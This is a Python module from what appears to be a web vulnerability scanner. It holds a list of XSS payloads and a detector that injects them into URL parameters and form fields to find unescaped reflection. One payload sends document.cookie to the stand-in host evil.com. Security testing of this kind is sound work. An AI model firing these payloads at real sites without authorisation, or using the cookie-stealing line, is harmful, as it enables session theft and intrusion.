"""
payloads/xss.py
===============
XSS payloads and the reflected-XSS detector that applies them to
URL query parameters and HTML forms.
"""

from __future__ import annotations

import time
import urllib.parse
from typing import List

from scanner.http_client import HttpClient
from scanner.findings    import Finding, FindingPrinter

# ── Payloads ──────────────────────────────────────────────────────────────────

PAYLOADS: List[str] = [
    # Classic script injection
    "<script>alert('XSS')</script>",
    # Image/event handler
    "<img src=x onerror=alert('XSS')>",
    "<img src=\"x\" onerror=\"alert('XSS')\">",
    # SVG
    "<svg onload=alert('XSS')>",
    # Quote-escape breakouts
    '"><script>alert("XSS")</script>',
    "'><script>alert('XSS')</script>",
    # Body event
    "<body onload=alert('XSS')>",
    # iframe javascript URI
    "<iframe src=javascript:alert('XSS')>",
    # Autofocus input
    "<input onfocus=alert('XSS') autofocus>",
    # HTML5 details tag
    "<details open ontoggle=alert('XSS')>",
    # Raw javascript: URI
    "javascript:alert('XSS')",
    # Dynamic document.write
    "<script>document.write('<img src=x onerror=alert(1)>')</script>",
    # JS string breakout
    "';alert('XSS')//",
    # Cookie exfiltration proof-of-concept
    "<script>fetch('https://evil.com?c='+document.cookie)</script>",
    # Legacy marquee
    "<marquee onstart=alert('XSS')>",
]

_SKIP_INPUT_TYPES = {"submit", "button", "image", "reset", "file", "checkbox", "radio"}


# ── Detector ──────────────────────────────────────────────────────────────────

class XSSDetector:
    """
    Tests URL parameters and form fields for reflected XSS by checking
    whether the injected payload appears unescaped in the response body.
    """

    def __init__(
        self,
        client:   HttpClient,
        findings: List[Finding],
        delay:    float = 0.5,
    ) -> None:
        self._client   = client
        self._findings = findings
        self._delay    = delay
        self._printer  = FindingPrinter()

    # ── Public ────────────────────────────────────────────────────────────────

    def test_url(self, url: str) -> None:
        """Test each query parameter in *url* for reflected XSS."""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        if not params:
            return

        for param in params:
            for payload in PAYLOADS:
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param] = payload
                new_qs   = urllib.parse.urlencode(test_params)
                test_url = urllib.parse.urlunparse(parsed._replace(query=new_qs))

                resp = self._client.get(test_url)
                if resp is None:
                    continue

                if self._detect(resp.text, payload):
                    f = Finding(
                        vuln_type="Reflected XSS",
                        severity="HIGH",
                        url=test_url,
                        parameter=param,
                        payload=payload,
                        evidence="Payload reflected unescaped in response body",
                    )
                    self._findings.append(f)
                    self._printer.print_finding(f)
                    break

                time.sleep(self._delay)

    def test_form(self, form: dict) -> None:
        """Test each text-like field in *form* for reflected XSS."""
        for field in form["inputs"]:
            if field["type"] in _SKIP_INPUT_TYPES:
                continue

            for payload in PAYLOADS:
                data = {f["name"]: f["value"] for f in form["inputs"]}
                data[field["name"]] = payload

                if form["method"] == "post":
                    resp = self._client.post(form["action"], data)
                else:
                    resp = self._client.get(form["action"], params=data)

                if resp is None:
                    continue

                if self._detect(resp.text, payload):
                    f = Finding(
                        vuln_type="Reflected XSS",
                        severity="HIGH",
                        url=form["action"],
                        parameter=field["name"],
                        payload=payload,
                        evidence="Payload reflected unescaped in response body",
                    )
                    self._findings.append(f)
                    self._printer.print_finding(f)
                    break

                time.sleep(self._delay)

    # ── Private ───────────────────────────────────────────────────────────────

    @staticmethod
    def _detect(body: str, payload: str) -> bool:
        """Return True if the payload appears verbatim in the response body."""
        return payload in body
